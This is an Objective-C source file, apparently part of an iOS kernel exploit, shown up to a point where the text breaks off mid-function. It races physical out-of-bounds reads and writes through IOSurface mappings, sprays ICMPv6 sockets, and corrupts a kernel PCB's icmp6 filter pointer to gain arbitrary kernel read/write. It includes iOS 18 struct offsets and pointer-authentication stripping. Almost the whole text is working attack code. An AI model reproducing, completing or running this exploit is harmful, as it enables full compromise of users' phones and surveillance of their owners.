#import <Foundation/Foundation.h>
#include <unistd.h>
#include <errno.h>
#include <string.h>
#include <mach/mach.h>
#include <mach-o/dyld.h>
#include <sys/utsname.h>
#include <sys/fileport.h>
#include <sys/socket.h>
#define IPPROTO_ICMPV6          58
#define ICMP6_FILTER            18
#include <pthread.h>
#import <IOSurface/IOSurfaceRef.h>
#include <sys/uio.h>
void IOSurfacePrefetchPages(IOSurfaceRef surface);

void darksword_restore_icmp6filt(void);
#define FAILURE(c) {fflush(stdout); darksword_restore_icmp6filt(); sleep(2); exit(c);}
#define PRINT_VAR(var) {printf(#var ": %#llx\n", var); fflush(stdout); sleep(2);}

// iOS 18.0+ struct layouts.  Two independent sources agree:
//   - rooootdev/lara kexploit/offsets.m, `if (>= 18.0)` block (line 878)
//   - static disassembly of 22B83 kernelcache (analysis/kernel/OFFSETS_22B83.md)
// The upstream opa334 defaults (0x228/0x150/0x18) are the iOS 15 values and are
// wrong here: 18.x moved so_usecount to 0x254, so_proto to 0x20 and pulled
// inp6_icmp6filt back to 0x148.
#define OFFSET_PCB_SOCKET 0x40
#define OFFSET_SOCKET_SO_COUNT 0x254
#define OFFSET_ICMP6FILT 0x148
#define OFFSET_SO_PROTO 0x20
#define OFFSET_PR_INPUT 0x28

#define OOB_OFFSET 0x100
#define OOB_SIZE 0xf00
#define OOB_PAGES_NUM 2

/* The CI lane cross-builds for plain arm64 (-target arm64-apple-ios15.0), so
 * __arm64e__ is not defined and the original fallback turned every PAC strip
 * into a no-op.  That is what broke kernel_base derivation on 2026-12-12
 * 13:23: protosw->pr_input read back as 0xc1b8fff0394b0000, i.e. a signed
 * 0xfffffff0394b0000, and early_kread64() then dereferenced the signature.
 *
 * Measured on 22B83: the kernel runs a 47-bit VA space, so the PAC occupies
 * bits 63:47 and the address is bits 46:0.  Canonicalising with
 * "(p & 0x7FFFFFFFFFFF) | 0xFFFF800000000000" recovers
 * 0x56d27ff037cb0d50 -> 0xfffffff037cb0d50 and 0x30b1fff037cd9548 ->
 * 0xfffffff037cd9548, and leaves already-canonical kernel pointers untouched.
 * It does not depend on which key or modifier signed the pointer. */
static inline uint64_t __xpaci_mask(uint64_t p)
{
    /* Leave plain user (0x0000....) and already-canonical kernel (0xffff....)
     * pointers alone; only values with a real signature in the top bits are
     * PAC-signed.  Without this split a user address such as 0x7ff030bb8000
     * would be "canonicalised" into kernel space and slip past the address
     * guards. */
    if ((p >> 48) == 0xFFFFULL || (p >> 48) == 0x0000ULL) {
        return p;
    }
    uint64_t v = p & 0x00007FFFFFFFFFFFULL;
    if (v & 0x0000400000000000ULL) {
        v |= 0xFFFF800000000000ULL;
    }
    return v;
}
#define __xpaci(x) __xpaci_mask(x)

void memset64(void *ptr, uint64_t val, size_t size)
{
	uint8_t *ptr8 = ptr;
	for (uint64_t idx = 0; idx < size; idx += sizeof(uint64_t)) {
		uint64_t *ptr64 = (uint64_t *)&ptr8[idx];
		*ptr64 = val;
	}
}

int readFd;
int writeFd;
kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);
kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t *address, mach_vm_size_t size, int flags);
kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address, mach_vm_size_t size);

int highestSuccessIdx = 0;
int successReadCount = 0;
struct iovec iov;
uint64_t randomMarker;
uint64_t wiredPageMarker;
mach_port_t pcObject = MACH_PORT_NULL;
mach_vm_address_t pcAddress = 0;
mach_vm_size_t pcSize;

NSMutableArray<NSNumber *> *socketPorts;
NSMutableArray<NSNumber *> *socketPcbIds;
#define GETSOCKOPT_READ_LEN 32
void *getsockoptReadData = NULL;

volatile uint8_t goSync = 0;
volatile uint8_t raceSync = 0;
volatile uint8_t freeThreadStart = 0;
volatile mach_vm_address_t freeTarget = 0;
volatile mach_vm_size_t freeTargetSize = 0;
volatile mem_entry_name_port_t targetObject = 0;
volatile memory_object_offset_t targetObjectOffset = 0;
volatile uint64_t gSearchMappingSize = 0;

NSMutableDictionary<NSNumber *, id> *gMlockDict;

int controlSocket = 0;
int rwSocket = 0;
uint64_t controlSocketPcb = 0;
uint64_t rwSocketPcb = 0;
uint64_t gControlGencnt = 0;
#define EARLY_KRW_LENGTH 0x20
uint8_t controlData[EARLY_KRW_LENGTH];

void setTargetKaddr(uint64_t where)
{
	memset(controlData, 0, EARLY_KRW_LENGTH);
	*(uint64_t *)controlData = where;
	int res = setsockopt(controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER, controlData, EARLY_KRW_LENGTH);
	if (res != 0) {
		printf("[-] setsockopt failed!!!\n");
		FAILURE(0);
	}
}

#define TARGET_FILE_SIZE (PAGE_SIZE * 0x2)
void *default_file_content;
char executablePath[PATH_MAX];
const char *executableName;

pthread_t freeThread;

void init_globals(void)
{
	socketPorts = [NSMutableArray new];
	socketPcbIds = [NSMutableArray new];
	getsockoptReadData = calloc(1, GETSOCKOPT_READ_LEN);
	gMlockDict = [NSMutableDictionary new];
	default_file_content = calloc(1, TARGET_FILE_SIZE);
	randomMarker         = (uint64_t)arc4random() << 32 | arc4random();
	wiredPageMarker      = (uint64_t)arc4random() << 32 | arc4random();
}

void create_target_file(const char *path) {
	FILE *f = fopen(path, "w");
	fwrite(default_file_content, 1, TARGET_FILE_SIZE, f);
	fclose(f);
}

void init_target_file()
{
	char *read_file_path = calloc(1, 1024);
    char *write_file_path = calloc(1, 1024);
	confstr(_CS_DARWIN_USER_TEMP_DIR, read_file_path, 1024);
    confstr(_CS_DARWIN_USER_TEMP_DIR, write_file_path, 1024);

	char read_file_name[100];
	char write_file_name[100];
	snprintf(read_file_name, 100, "/%u", arc4random());
	snprintf(write_file_name, 100, "/%u", arc4random());

	strcat(read_file_path, read_file_name);
	strcat(write_file_path, write_file_name);

	create_target_file(read_file_path);
    create_target_file(write_file_path);

	readFd  = open(read_file_path, O_RDWR);
    writeFd = open(write_file_path, O_RDWR);

	printf("[+] readFd: %d\n", readFd);
	printf("[+] writeFd: %d\n", writeFd);

	remove(read_file_path);
    remove(write_file_path);
    fcntl(readFd, F_NOCACHE, 1);
    fcntl(writeFd, F_NOCACHE, 1);
}

void *free_thread(void *arg)
{
	while (freeThreadStart == 0);

	while (goSync == 0);

	while (goSync != 0) {
		while (raceSync == 0);

		mach_vm_address_t mapTarget = freeTarget;
		mach_vm_size_t mapSize = freeTargetSize;
		if (gSearchMappingSize && targetObjectOffset + mapSize > gSearchMappingSize) {
			if (targetObjectOffset >= gSearchMappingSize) {
				raceSync = 0;
				continue;
			}
			mapSize = gSearchMappingSize - targetObjectOffset;
		}

		kern_return_t kr = KERN_FAILURE;
		int lastErr = 0;
		for (int mapTry = 0; mapTry < 64; mapTry++) {
			kr = mach_vm_map(mach_task_self(),
							 &mapTarget,
							 mapSize,
							 0,
							 VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
							 targetObject,
							 targetObjectOffset,
							 0,
							 VM_PROT_DEFAULT,
							 VM_PROT_DEFAULT,
							 VM_INHERIT_NONE);
			if (kr == KERN_SUCCESS) break;
			lastErr = kr;
			mapTarget = freeTarget;
			usleep(100);
		}

		if (kr != KERN_SUCCESS) {
			printf("[-] mach_vm_map failed, skip round: kr=%d (%s) target=%#llx size=%#llx offset=%#llx\n",
				   lastErr, mach_error_string(lastErr), (uint64_t)freeTarget, (uint64_t)mapSize, (uint64_t)targetObjectOffset);
			raceSync = 0;
			continue;
		}

		raceSync = 0;
	}

	return NULL;
}

fileport_t spray_socket(NSMutableArray *socketPorts, NSMutableArray *socketPcbIds)
{
	int fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
	if (fd == -1) {
		printf("[-] socket create failed!!!");
		return fd;
	}

	fileport_t outputSocketPort = 0;
	fileport_makeport(fd, &outputSocketPort);
	close(fd);

	void *socketInfo = calloc(1, 0x400);
	int r = syscall(336, 6, getpid(), 3, outputSocketPort, socketInfo, 0x400);
	uint64_t inp_gencnt = *(uint64_t *)((uintptr_t)socketInfo + 0x110);

	[socketPorts addObject:@(outputSocketPort)];
	[socketPcbIds addObject:@(inp_gencnt)];
	return outputSocketPort;
}

void sockets_release(NSMutableArray *socketPorts, NSMutableArray *socketPcbIds)
{
	while (socketPorts.lastObject) {
		mach_port_deallocate(mach_task_self(), ((NSNumber *)socketPorts.lastObject).unsignedIntValue);
		[socketPorts removeLastObject];
		[socketPcbIds removeLastObject];
	}
}

IOSurfaceRef create_surface_with_address(uint64_t address, uint64_t size) {
	IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)@{
		@"IOSurfaceAddress": @(address),
		@"IOSurfaceAllocSize": @(size)
	});

	IOSurfacePrefetchPages(surface);

	return surface;
}

void surface_mlock(uint64_t address, uint64_t size)
{
	gMlockDict[@(address)] = (__bridge id)create_surface_with_address(address, size);
}

void surface_munlock(uint64_t address, uint64_t size)
{
	IOSurfaceRef ref = (__bridge IOSurfaceRef)gMlockDict[@(address)];
	if (ref) {
		CFRelease(ref);
		[gMlockDict removeObjectForKey:@(address)];
	}
}


void pe_init(void)
{
	init_target_file();

	if (!executableName) {
		uint32_t sz = PATH_MAX;
		_NSGetExecutablePath(executablePath, &sz);
		executableName = strrchr(executablePath, '/');
		if (executableName) {
			executableName++;
		}
		else {
			executableName = executablePath;
		}
	}

	pthread_create(&freeThread, NULL, free_thread, NULL);
}

void create_physically_contiguous_mapping(mach_port_t *port, mach_vm_address_t *address, mach_vm_size_t size)
{
	NSDictionary *params = @{
		(__bridge id)kIOSurfaceAllocSize : @(size),
		@"IOSurfaceMemoryRegion" : @"PurpleGfxMem",
	};

	IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)params);

	if (!surface) {
		printf("[-] Failed to create surface!!!\n");
		FAILURE(0);
	}

	void *physicalMappingAddress = IOSurfaceGetBaseAddress(surface);
	printf("[+] physicalMappingAddress: %p\n", physicalMappingAddress);

	mach_port_t memoryObject;
	kern_return_t kr = mach_make_memory_entry_64(mach_task_self(), &size, (mach_vm_address_t)physicalMappingAddress, VM_PROT_DEFAULT, &memoryObject, 0);
	if (!surface) {
		printf("[-] mach_make_memory_entry_64 failed!!!\n");
		FAILURE(0);
	}

	mach_vm_address_t newMappingAddress;
	kr = mach_vm_map(mach_task_self(), &newMappingAddress, size, 0, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR, memoryObject, 0, 0, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);

	if (kr != KERN_SUCCESS) {
		printf("[-] mach_vm_map failed!!!\n");
		FAILURE(0);
	}

	CFRelease(surface);
	*port = memoryObject;
	*address = newMappingAddress;
}

void initialize_physical_read_write(uint64_t contiguous_mapping_size)
{
	pcSize = contiguous_mapping_size;
	create_physically_contiguous_mapping(&pcObject, &pcAddress, pcSize);
	printf("[+] pcObject: %u\n", pcObject);
	printf("[+] pcAddress: %#llx\n", pcAddress);
	memset64((void *)pcAddress, randomMarker, pcSize);
	freeTarget = pcAddress,
	freeTargetSize = pcSize;
	freeThreadStart = 1;
	goSync = 1;
}

kern_return_t physical_oob_read_mo(mach_port_t memoryObject, mach_vm_offset_t memoryObjectOffset, mach_vm_size_t size, mach_vm_offset_t offset, void *buffer)
{
	targetObject = memoryObject;
	targetObjectOffset = memoryObjectOffset;
	iov.iov_base = (void *)(pcAddress + 0x3f00);
	iov.iov_len = offset + size;
	*(uint64_t *)buffer = randomMarker;
	*(uint64_t *)(pcAddress + 0x3f00 + offset) = randomMarker;

	bool readRaceSucceeded = false;
	int w = 0;
	for (int tryIdx = 0; tryIdx < highestSuccessIdx + 100; tryIdx++) {
		raceSync = 1;
		w = pwritev(readFd, &iov, 1, 0x3f00);
		while (raceSync == 1);

		kern_return_t kr = mach_vm_map(mach_task_self(),
									   &pcAddress,
									   pcSize,
									   0,
									   VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
									   pcObject,
									   0,
									   0,
									   VM_PROT_DEFAULT,
									   VM_PROT_DEFAULT,
									   VM_INHERIT_NONE);
		if (kr != KERN_SUCCESS) {
			printf("[+] mach_vm_map failed!!! kr=%d (%s) addr=%#llx\n", kr, mach_error_string(kr), (uint64_t)pcAddress);
			FAILURE(0);
		}
		if (w == -1) {
			int r = pread(readFd, buffer, size, 0x3f00 + offset);
			uint64_t marker = *(uint64_t *)buffer;
			if (marker != randomMarker) {
				readRaceSucceeded = true;
				successReadCount++;
				if (tryIdx > highestSuccessIdx) {
					highestSuccessIdx = tryIdx;
				}
				break;
			} else {
				usleep(1);
			}
		}
		if (tryIdx == 500) {
			break;
		}
	}
	targetObject = 0;
	if (!readRaceSucceeded) return 1;
	return KERN_SUCCESS;
}

kern_return_t physical_oob_read_mo_with_retry(mach_port_t memoryObject, mach_vm_offset_t memoryObjectOffset, mach_vm_size_t size, mach_vm_offset_t offset, void *buffer)
{
	kern_return_t kr;
	do {
		kr = physical_oob_read_mo(memoryObject, memoryObjectOffset, size, offset, buffer);
	} while (kr != KERN_SUCCESS);
	return kr;
}

void physical_oob_write_mo(mach_port_t memoryObject, mach_vm_offset_t memoryObjectOffset, mach_vm_size_t size, mach_vm_offset_t offset, void *buffer)
{
	targetObject = memoryObject;
	targetObjectOffset = memoryObjectOffset;
	iov.iov_base = (void *)(pcAddress + 0x3f00);
	iov.iov_len = offset + size;

	pwrite(writeFd, buffer, size, 0x3f00 + offset);
	for (int tryIdx = 0; tryIdx < 20; tryIdx++) {
		raceSync = 1;
		preadv(writeFd, &iov, 1, 0x3f00);
		while (raceSync == 1);
		kern_return_t kr = mach_vm_map(mach_task_self(), 
						 &pcAddress,
						 pcSize, 
						 0, 
						 VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, 
						 pcObject, 
						 0, 
						 0, 
						 VM_PROT_DEFAULT,
						 VM_PROT_DEFAULT,
						 VM_INHERIT_NONE);
						 
		if (kr != KERN_SUCCESS) {
			printf("[-] mach_vm_map failed!!! kr=%d (%s) addr=%#llx\n", kr, mach_error_string(kr), (uint64_t)pcAddress);
			FAILURE(0);
		}
	}
	targetObject = 0;
}

void set_target_kaddr(uint64_t where)
{
	/* Last line of defence: copyio panics the whole phone when a copyout
	 * source is not in the kernel range (copy_validate_kernel_addr @
	 * copyio.c:217).  A wrong PCB pointer turns into exactly such an address,
	 * so refuse anything that is not 0xffff....  Callers get EFAULT-free
	 * garbage back instead of a panic. */
	if ((where & 0xFFFF000000000000ULL) != 0xFFFF000000000000ULL) {
		printf("[-] set_target_kaddr(%#llx) refused: not a kernel address\n", where);
		return;
	}
	memset(controlData, 0, EARLY_KRW_LENGTH);
	*(uint64_t *)controlData = where;
	int res = setsockopt(controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER, controlData, EARLY_KRW_LENGTH);
	if (res != 0) {
		printf("[-] setsockopt failed!!!");
		FAILURE(0);
	}
}

void early_kread(uint64_t where, void *read_buf, size_t size)
{
	if (size > EARLY_KRW_LENGTH) {
      printf("[!] error: (size > EARLY_KRW_LENGTH)\n");
      FAILURE(0);
    }
    if ((where & 0xFFFF000000000000ULL) != 0xFFFF000000000000ULL) {
		printf("[-] early_kread(%#llx,%zu) refused: not a kernel address\n", where, size);
		memset(read_buf, 0, size);
		return;
	}
    set_target_kaddr(where);
    socklen_t read_data_length = size;
    int res = getsockopt(rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, read_buf, &read_data_length);
    if (res != 0) {
		printf("[-] getsockopt failed!!! fd=%d errno=%d (%s) where=%#llx len=%d\n",
		       rwSocket, errno, strerror(errno), where, (int)size);
		FAILURE(0);
    }
}

uint64_t early_kread64(uint64_t where)
{
	uint64_t value = 0;
	early_kread(where, &value, sizeof(value));
	return value;
}

void early_kwrite32bytes(uint64_t where, uint8_t writeBuf[EARLY_KRW_LENGTH])
{
	if ((where & 0xFFFF000000000000ULL) != 0xFFFF000000000000ULL) {
		printf("[-] early_kwrite(%#llx) refused: not a kernel address\n", where);
		return;
	}
	set_target_kaddr(where);
	int res = setsockopt(rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, writeBuf, EARLY_KRW_LENGTH);
	if (res != 0) {
		printf("[-] setsockopt failed!!!");
		FAILURE(0);
	}
}

void early_kwrite64(uint64_t where, uint64_t what)
{
	uint8_t writeBuf[EARLY_KRW_LENGTH];
	early_kread(where, writeBuf, EARLY_KRW_LENGTH);
	*(uint64_t *)writeBuf = what;
	early_kwrite32bytes(where, writeBuf);
}

/* ---------------------------------------------------------------------------
 * Undo support for the icmp6 filter hijack.
 *
 * Pointing inp6_icmp6filt at another PCB is what turns the socket into an
 * arbitrary read/write primitive, but the pointer is still owned by the
 * socket: closing it frees a pointer that lives inside a different
 * allocation, corrupts the zone freelist, and panics the phone a minute
 * later (the 2026-12-12 13:16/13:25/13:29 panics are all "Kernel data abort"
 * in kernel_task on a PAC-shaped far address).  Every path that stops using
 * the primitive must therefore put the original 16 bytes back.
 * ------------------------------------------------------------------------- */
static mach_port_t gRestoreObject;
static mach_vm_offset_t gRestoreSeek;
static uint64_t gRestorePcbOff;
static uint64_t gRestoreFilt[2];
static int gRestoreValid;

void darksword_restore_icmp6filt(void)
{
	if (!gRestoreValid) {
		return;
	}
	gRestoreValid = 0;
	void *buf = calloc(1, OOB_SIZE);
	if (!buf) {
		return;
	}
	physical_oob_read_mo_with_retry(gRestoreObject, gRestoreSeek, OOB_SIZE, OOB_OFFSET, buf);
	*(uint64_t *)((uintptr_t)buf + gRestorePcbOff + OFFSET_ICMP6FILT) = gRestoreFilt[0];
	*(uint64_t *)((uintptr_t)buf + gRestorePcbOff + OFFSET_ICMP6FILT + 8) = gRestoreFilt[1];
	physical_oob_write_mo(gRestoreObject, gRestoreSeek, OOB_SIZE, OOB_OFFSET, buf);
	free(buf);
	printf("[+] icmp6filt restored\n");
	fflush(stdout);
}

/* The zone map on 22B83 runs 0xffffffdc........ - 0xffffffe2........; kernel
 * __DATA sits at 0xfffffff0........, user memory at 0x0000000........ and
 * 0x7ff........  A recycled page that happens to carry a plausible gencnt is
 * otherwise indistinguishable from a PCB, and corrupting one is what turns a
 * failed attempt into a kernel panic on the next free().  Every pointer we
 * are about to trust has to fall inside the zone map. */
static inline bool ax_kheap_ptr(uint64_t p)
{
	return p >= 0xffffffdc00000000ULL && p < 0xffffffe300000000ULL;
}

int gDryRunCandidates = 0;

int find_and_corrupt_socket(mach_port_t memoryObject, mach_vm_offset_t seekingOffset, void *readBuffer, void *writeBuffer, NSMutableArray *targetInpGencntList, bool doRead)
{
	if (doRead) {
		physical_oob_read_mo_with_retry(memoryObject, seekingOffset, OOB_SIZE, OOB_OFFSET, readBuffer);
	}

	int searchStartIdx = 0;
	bool targetFound = false;
	uint64_t pcbStartOffset = 0;

	// Primary identification: every sprayed socket got an inp_gencnt from
	// syscall(336) and we recorded all of them. The inpcb keeps that value at
	// +0x78, so a qword inside [firstPcbId, lastPcbId] pins the struct base
	// without relying on the process-name string (which matches text pages and
	// produced the 0x6c202c6f6e3a6e69 false positive).
	uint64_t firstPcbId = socketPcbIds.firstObject.unsignedLongLongValue;
	uint64_t lastPcbId = socketPcbIds.lastObject.unsignedLongLongValue;
	int rejected = 0;
	for (uint64_t off = 0; off + 0x200 <= OOB_SIZE; off += 8) {
		uint64_t gencnt = *(uint64_t *)((uintptr_t)readBuffer + off + 0x78);
		if (gencnt < firstPcbId || gencnt > lastPcbId) {
			continue;
		}
		uint64_t sockPtr = *(uint64_t *)((uintptr_t)readBuffer + off + OFFSET_PCB_SOCKET);
		uint64_t nextPcb = *(uint64_t *)((uintptr_t)readBuffer + off + 0x28);
		uint64_t filt0 = *(uint64_t *)((uintptr_t)readBuffer + off + OFFSET_ICMP6FILT);
		if (rejected < 12) {
			printf("[d] cand off=%#llx gen=%#llx sock=%#llx next=%#llx filt=%#llx\n",
			       off, gencnt, sockPtr, nextPcb, filt0);
			rejected++;
		}
		if (!ax_kheap_ptr(sockPtr) || (sockPtr & 0xF) != 0) {
			continue;
		}
		/* inp_list linkage: a real PCB points into the kernel heap.  Random
		 * page contents that happen to carry a plausible gencnt and socket
		 * pointer almost never do, and every false positive we accept costs
		 * a corrupted filter pointer (i.e. a later panic). */
		if (!ax_kheap_ptr(nextPcb) || (nextPcb & 0xF) != 0) {
			continue;
		}
		/* inp6_icmp6filt is either NULL or an mbuf-sized kernel buffer. */
		if (filt0 != 0 && !ax_kheap_ptr(filt0)) {
			continue;
		}
		pcbStartOffset = off;
		targetFound = true;
		break;
	}

	// Secondary identification, ported from rooootdev/lara: a freshly attached
	// ICMPv6 PCB carries inp6_cksum = -1 at pcb+0x150, so the 8-byte pattern
	// 0x0000ffffffffffff sits exactly (OFFSET_ICMP6FILT + 8) past the PCB base.
	// This is the same anchor lara uses; it catches a PCB whose gencnt was
	// already recycled out of [firstPcbId, lastPcbId].
	if (!targetFound) {
		const uint64_t marker = 0x0000ffffffffffffULL;
		for (uint64_t off = OFFSET_ICMP6FILT + 8; off + 8 <= OOB_SIZE; off += 8) {
			if (*(uint64_t *)((uintptr_t)readBuffer + off) != marker) {
				continue;
			}
			uint64_t cand = off - (OFFSET_ICMP6FILT + 8);
			if (cand + 0x200 > OOB_SIZE) {
				continue;
			}
			uint64_t gencnt = *(uint64_t *)((uintptr_t)readBuffer + cand + 0x78);
			if (gencnt < firstPcbId || gencnt > lastPcbId) {
				continue;
			}
			uint64_t sockPtr = *(uint64_t *)((uintptr_t)readBuffer + cand + OFFSET_PCB_SOCKET);
			if (!ax_kheap_ptr(sockPtr) || (sockPtr & 0xF) != 0) {
				continue;
			}
			uint64_t nextPcb = *(uint64_t *)((uintptr_t)readBuffer + cand + 0x28);
			if (!ax_kheap_ptr(nextPcb) || (nextPcb & 0xF) != 0) {
				continue;
			}
			uint64_t filt0 = *(uint64_t *)((uintptr_t)readBuffer + cand + OFFSET_ICMP6FILT);
			if (filt0 != 0 && !ax_kheap_ptr(filt0)) {
				continue;
			}
			pcbStartOffset = cand;
			targetFound = true;
			printf("[+] pcb found by icmp6 marker at %#llx\n", off);
			break;
		}
	}

	if (!targetFound) {
		void *found = NULL;
		do {
			found = memmem(readBuffer + searchStartIdx, OOB_SIZE - searchStartIdx, executableName, strlen(executableName));
			if (found) {
				pcbStartOffset = (uint64_t)found - (uint64_t)readBuffer & 0xFFFFFFFFFFFFFC00;
				uint64_t gencnt = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + 0x78);
				uint64_t nextPcb = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + 0x28);
				uint64_t sockPtr = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + OFFSET_PCB_SOCKET);
				/* The executable name also appears in our own user pages, so
				 * this path needs the same kernel-pointer sanity checks the
				 * gencnt path uses.  Without them a text page is taken for a
				 * PCB and the filter hijack writes a user address into
				 * inp6_icmp6filt, which panics in copy_validate_kernel_addr
				 * the moment getsockopt() reads it back. */
				if (gencnt >= firstPcbId && gencnt <= lastPcbId &&
				    ax_kheap_ptr(nextPcb) && (nextPcb & 0xF) == 0 &&
				    ax_kheap_ptr(sockPtr) && (sockPtr & 0xF) == 0) {
					targetFound = true;
					break;
				}
			}
			searchStartIdx += 0x400;
		} while (found == NULL && searchStartIdx < OOB_SIZE);
	}

	if (targetFound) {
		printf("[+] pcbStartOffset: %#llx\n", pcbStartOffset);
		uint64_t targetInpGencnt = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + 0x78);
		printf("[+] targetInpGencnt: %#llx\n", targetInpGencnt);
		if (targetInpGencnt == socketPcbIds.lastObject.unsignedLongLongValue) {
			printf("[-] Found last PCB\n");
			return -1;
		}
		bool isOurPcd = false;
		int controlSocketIdx = 0;
		for (int sockIdx = 0; sockIdx < socketPorts.count; sockIdx++) {
			if (socketPcbIds[sockIdx].unsignedLongLongValue == targetInpGencnt) {
				isOurPcd = true;
				controlSocketIdx = sockIdx;
				break;
			}
		}
		if (!isOurPcd) {
			printf("[-] Found freed PCB Page!\n");
			return -1;
		}
		if ([targetInpGencntList containsObject:@(targetInpGencnt)]) {
			printf("[-] Found old PCB Page!!!!\n");
			return -1;
		} else {
			[targetInpGencntList addObject:@(targetInpGencnt)];
		}
		uint64_t inpListNextPointer = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + 0x28) - 0x20;
		uint64_t icmp6Filter = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + OFFSET_ICMP6FILT);
		printf("[+] inpListNextPointer: %#llx\n", inpListNextPointer);
		printf("[+] icmp6Filter: %#llx\n", icmp6Filter);
		/* Never let a user address become inp6_icmp6filt: getsockopt() copies
		 * from it in kernel context and copyio panics on a non-kernel source. */
		if (!ax_kheap_ptr(inpListNextPointer) || (inpListNextPointer & 0xF) != 0 ||
		    (icmp6Filter != 0 && !ax_kheap_ptr(icmp6Filter))) {
			printf("[-] candidate rejected: next %#llx filt %#llx outside the zone map\n",
			       inpListNextPointer, icmp6Filter);
			return -1;
		}
		rwSocketPcb = inpListNextPointer;
		if (getenv("AX_DRYRUN")) {
			gDryRunCandidates++;
			printf("[d] DRYRUN would corrupt pcb=%#llx next=%#llx filt=%#llx\n",
			       inpListNextPointer + 0x20, inpListNextPointer, icmp6Filter);
			return -1;
		}
		memcpy(writeBuffer, readBuffer, OOB_SIZE);
		*(uint64_t *)((uintptr_t)writeBuffer + pcbStartOffset + OFFSET_ICMP6FILT) = inpListNextPointer + OFFSET_ICMP6FILT;
		*(uint64_t *)((uintptr_t)writeBuffer + pcbStartOffset + OFFSET_ICMP6FILT + 8) = 0;

		printf("[+] Corrupting icmp6filter pointer...\n");
		gRestoreObject = memoryObject;
		gRestoreSeek = seekingOffset;
		gRestorePcbOff = pcbStartOffset;
		gRestoreFilt[0] = icmp6Filter;
		gRestoreFilt[1] = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + OFFSET_ICMP6FILT + 8);
		gRestoreValid = 1;
		for (int corruptTry = 0; corruptTry < 4000; corruptTry++) {
			physical_oob_write_mo(memoryObject, seekingOffset, OOB_SIZE, OOB_OFFSET, writeBuffer);
			physical_oob_read_mo_with_retry(memoryObject, seekingOffset, OOB_SIZE, OOB_OFFSET, readBuffer);
			uint64_t newIcmp6Filter = *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + OFFSET_ICMP6FILT);
			if (newIcmp6Filter == inpListNextPointer + OFFSET_ICMP6FILT) {
				printf("[+] target corrupted: %#llx\n", *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + OFFSET_ICMP6FILT));
				break;
			}
			if (corruptTry == 3999) {
				printf("[-] corrupt icmp6filter gave up after %d tries\n", corruptTry + 1);
				return -1;
			}
		}
		int sock = fileport_makefd((fileport_t)socketPorts[controlSocketIdx].unsignedLongLongValue);
		socklen_t len = GETSOCKOPT_READ_LEN;
		printf("[i] probing idx %d fd=%d target=%#llx\n", controlSocketIdx, sock,
		       inpListNextPointer + OFFSET_ICMP6FILT);
		int res = getsockopt(sock, IPPROTO_ICMPV6, ICMP6_FILTER, getsockoptReadData, &len);
		if (res != 0) {
			printf("[-] getsockopt failed!!!\n");
			FAILURE(0);
		}
		uint64_t marker = *(uint64_t *)getsockoptReadData;
		if (marker != -1) {
			printf("[+] Found control_socket at idx: %u\n", controlSocketIdx);
			controlSocket = sock;
			rwSocket = fileport_makefd((fileport_t)socketPorts[controlSocketIdx + 1].unsignedLongLongValue);
			gControlGencnt = targetInpGencnt;
			return KERN_SUCCESS;
		}
		else {
			printf("[-] Failed to corrupt control_socket at idx: %u\n", controlSocketIdx);
			/* Not our socket: put its filter back before moving on, or the
			 * close() at process exit frees a foreign pointer. */
			darksword_restore_icmp6filt();
		}
	}
	return -1;
}

bool isA18Device = false;

void pe_v1(void)
{
	uint64_t totalSearchMappingPagesNum = isA18Device ? (0x10 * 0x10) : (0x1000 * 0x10);
	uint64_t searchMappingSize = isA18Device ? (0x10 * PAGE_SIZE) : (0x2000 * PAGE_SIZE);
	uint64_t totalSearchMappingSize = totalSearchMappingPagesNum * PAGE_SIZE;
	uint64_t searchMappingNum = totalSearchMappingSize / searchMappingSize;
	gSearchMappingSize = searchMappingSize;

	printf("[i] totalSearchMappingPagesNum: %#llx\n", totalSearchMappingPagesNum);
	printf("[i] searchMappingSize: %#llx\n", searchMappingSize);
	printf("[i] totalSearchMappingSize: %#llx\n", totalSearchMappingSize);
	printf("[i] searchMappingNum: %#llx\n", searchMappingNum);

	void *readBuffer = calloc(1, OOB_SIZE);
	void *writeBuffer = calloc(1, OOB_SIZE);
	initialize_physical_read_write(OOB_PAGES_NUM * PAGE_SIZE);
	mach_vm_address_t wiredMapping = 0;
	mach_vm_size_t wiredMappingSize = 1024ULL * 1024ULL * 1024ULL * 3ULL;
	kern_return_t kr = KERN_SUCCESS;
	if (isA18Device) {
		kr = mach_vm_allocate(mach_task_self(), &wiredMapping, wiredMappingSize, VM_FLAGS_ANYWHERE);
		printf("[+] wiredMapping: %#llx\n", wiredMapping);
	}
	NSMutableArray *targetInpGencntList = [NSMutableArray new];
	while (true) {
		if (isA18Device) {
			surface_mlock(wiredMapping, wiredMappingSize);
			for (int s = 0; s < (wiredMappingSize / 0x4000); s++) {
				*(uint64_t *)(wiredMapping + s + 0x4000) = 0;
			}
		}
		NSMutableArray<NSNumber *> *searchMappings = [NSMutableArray new];
		for (uint64_t s = 0; s < searchMappingNum; s++) {
			mach_vm_address_t searchMappingAddress = 0;
